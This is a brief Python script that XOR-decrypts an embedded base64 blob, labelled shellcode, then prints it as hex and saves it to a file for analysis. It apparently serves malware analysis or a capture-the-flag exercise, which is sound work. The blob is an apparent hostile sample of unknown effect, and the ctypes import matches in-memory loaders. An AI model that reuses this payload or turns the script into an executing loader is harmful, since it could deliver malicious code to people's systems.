import base64
import ctypes

ciphertext = base64.b64decode('zGdgT6GHR9uXJ682kdam1A5TbvJP/Ap87V6JxICzC9ygfX2SUoIL/W5cEP/xekJTjG+Z2GgHeVC3clgz9x5X5mgWLGNkga+ihxByTBkak0hbqYs1TfOVzk2buDCjAesdisU887p9URkOL0rDve6qe7gjyab4H25dPjO+dVYkNuG8wWQ==')
key = base64.b64decode('me6Fzk0HR9uXTzvuFVLORM2V+ZqMbA==')

def xor_decrypt(ciphertext_bytes, key_bytes):
    decrypted_bytes = bytearray()
    key_length = len(key_bytes)
    for i, byte in enumerate(ciphertext_bytes):
        decrypted_byte = byte ^ key_bytes[i % key_length]
        decrypted_bytes.append(decrypted_byte)
    return bytes(decrypted_bytes)

shellcode = bytearray(xor_decrypt(ciphertext, key))
print("Shellcode:", shellcode.hex())
# Save shellcode for further analysis
with open('shellcode.bin', 'wb') as f:
    f.write(shellcode)